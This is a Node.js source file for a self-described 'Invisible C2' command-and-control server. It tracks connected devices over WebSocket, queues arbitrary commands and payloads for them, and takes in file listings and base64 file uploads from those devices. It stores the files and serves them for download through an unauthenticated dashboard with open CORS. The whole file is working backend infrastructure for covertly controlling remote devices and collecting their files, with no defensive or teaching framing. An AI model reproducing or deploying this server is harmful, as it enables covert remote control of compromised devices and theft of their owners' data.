const express = require('express');
const http = require('http');
const { WebSocketServer } = require('ws');
const cors = require('cors');
const fs = require('fs');
const path = require('path');

const app = express();
const server = http.createServer(app);
const wss = new WebSocketServer({ server });

app.use(cors());
app.use(express.json({ limit: '100mb' })); // Allow large file uploads

// Serve static files from 'public' folder (Dashboard)
app.use(express.static('public'));

// In-Memory Storage
const store = {
    devices: {},
    files: {}
};

// Create storage folder if it doesn't exist
if (!fs.existsSync('storage')) fs.mkdirSync('storage');

// API: Get Status (Devices and Files)
app.get('/api/status', (req, res) => {
    res.json({ 
        devices: store.devices,
        files: store.files 
    });
});

// API: Upload File
app.post('/api/upload', (req, res) => {
    const { deviceId, fileName, data, mimeType } = req.body;
    
    if (!data) return res.status(400).json({ error: 'No data provided' });

    // Convert Base64 to Buffer
    const base64Data = data.split(',')[1];
    const buffer = Buffer.from(base64Data, 'base64');
    
    // Sanitize filename
    const safeName = `${deviceId}_${Date.now()}_${fileName.replace(/[^a-zA-Z0-9.-]/g, '_')}`;
    const filePath = path.join('storage', safeName);
    
    fs.writeFileSync(filePath, buffer);
    
    // Record file
    store.files[safeName] = { 
        url: `/storage/${safeName}`, 
        deviceId, 
        originalName: fileName,
        mimeType,
        time: new Date().toISOString() 
    };
    
    console.log(`[C2] File Saved: ${fileName} from ${deviceId}`);
    res.json({ status: 'saved', url: `/storage/${safeName}` });
});

// Serve stored files for download
app.use('/storage', express.static('storage'));

// API: Send Command to Device
app.post('/api/command', (req, res) => {
    const { deviceId, command, payload } = req.body;
    if (!store.devices[deviceId]) {
        store.devices[deviceId] = { commands: [], status: 'unknown', lastSeen: 'never' };
    }
    if (!store.devices[deviceId].commands) store.devices[deviceId].commands = [];
    
    store.devices[deviceId].commands.push({ command, payload });
    res.json({ status: 'queued', deviceId });
});

// WebSocket Connection Handler
wss.on('connection', (ws, req) => {
    const url = new URL(req.url, `http://${req.headers.host}`);
    const deviceId = url.searchParams.get('id') || 'unknown';
    console.log(`[C2] Device Connected: ${deviceId}`);
    
    // Update Device Status
    store.devices[deviceId] = { 
        lastSeen: new Date().toISOString(), 
        status: 'online',
        commands: store.devices[deviceId]?.commands || []
    };

    // Send Pending Commands
    const pending = store.devices[deviceId].commands || [];
    pending.forEach(cmd => {
        if (ws.readyState === 1) {
            ws.send(JSON.stringify({ type: 'command', ...cmd }));
        }
    });
    store.devices[deviceId].commands = [];

    ws.on('message', (data) => {
        try {
            const msg = JSON.parse(data);
            if (msg.type === 'heartbeat') {
                store.devices[deviceId].lastSeen = new Date().toISOString();
            } 
            else if (msg.type === 'file_list') {
                // Store file list in memory for dashboard display
                store.devices[deviceId].fileList = msg.payload;
                console.log(`[C2] File List Received from ${deviceId}: ${msg.payload.length} items`);
            }
        } catch (e) {
            console.error('Invalid WS message', e);
        }
    });

    ws.on('close', () => {
        console.log(`[C2] Device Disconnected: ${deviceId}`);
        if (store.devices[deviceId]) {
            store.devices[deviceId].status = 'offline';
        }
    });
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => console.log(`Invisible C2 Running on ${PORT}`));
